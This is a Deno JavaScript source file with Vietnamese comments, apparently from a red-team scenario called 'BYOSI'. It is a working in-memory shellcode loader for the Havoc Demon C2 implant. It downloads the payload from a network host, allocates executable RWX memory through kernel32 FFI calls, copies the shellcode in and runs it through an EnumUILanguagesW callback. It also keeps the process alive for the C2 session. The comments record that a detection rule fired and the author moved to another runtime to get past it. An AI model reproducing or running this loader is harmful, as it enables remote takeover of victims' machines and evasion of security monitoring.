// Scenario 7 — BYOSI: Deno (signed runtime) nạp Havoc Demon shellcode trong bộ nhớ
// [bản thử — đã bỏ sang Bun sau khi rule 'Suspicious JavaScript Execution via Deno' bắn 7 lần lúc 11:28Z]
// Cách chạy trên victim:
//   deno.exe run --allow-net --allow-ffi http://192.168.100.1:8080/loader.js
// (Deno đời cũ có thể cần thêm --unstable-ffi)
// Kỹ thuật theo bài "Bring Your Own Interpreter" (g3tsyst3m): FFI -> VirtualAllocExNuma (RWX)
// -> memcpy shellcode -> gọi shellcode qua callback EnumUILanguagesW.

const SHELLCODE_URL = new URL("./demon.x64.bin", import.meta.url).href;

const kernel32 = Deno.dlopen("kernel32.dll", {
  GetCurrentProcess: { parameters: [], result: "pointer" },
  VirtualAllocExNuma: {
    parameters: ["pointer", "pointer", "usize", "u32", "u32", "u32"],
    result: "pointer",
  },
  VirtualFree: {
    parameters: ["pointer", "usize", "u32"],
    result: "bool",
  },
  EnumUILanguagesW: {
    parameters: ["pointer", "u32", "isize"],
    result: "bool",
  },
});

const msvcrt = Deno.dlopen("msvcrt.dll", {
  memcpy: {
    parameters: ["pointer", "pointer", "usize"],
    result: "pointer",
  },
});

const MEM_COMMIT = 0x1000;
const MEM_RESERVE = 0x2000;
const PAGE_EXECUTE_READWRITE = 0x40;

const res = await fetch(SHELLCODE_URL);
if (!res.ok) {
  console.error("[-] fetch shellcode that bai:", res.status, SHELLCODE_URL);
  Deno.exit(1);
}
const shellcode = new Uint8Array(await res.arrayBuffer());
console.log("[+] shellcode " + shellcode.length + " bytes: " + SHELLCODE_URL);

const hProcess = kernel32.symbols.GetCurrentProcess();
const exec = kernel32.symbols.VirtualAllocExNuma(
  hProcess,
  null,
  shellcode.length,
  MEM_COMMIT | MEM_RESERVE,
  PAGE_EXECUTE_READWRITE,
  0,
);
if (exec === null) {
  console.error("[-] VirtualAllocExNuma that bai");
  Deno.exit(1);
}

msvcrt.symbols.memcpy(exec, Deno.UnsafePointer.of(shellcode), shellcode.length);
console.log("[+] shellcode da copy vao RWX, goi qua callback EnumUILanguagesW ...");

// Neu shellcode chay vong lap (Demon) thi ham nay se khong tra ve.
kernel32.symbols.EnumUILanguagesW(exec, 0, 0);

// Neu tra ve (shellcode tach thread roi return) thi giu process song de session khong chet.
console.log("[+] callback da tra ve — giu tien trinh song cho phien C2");
setInterval(() => {}, 1 << 30);
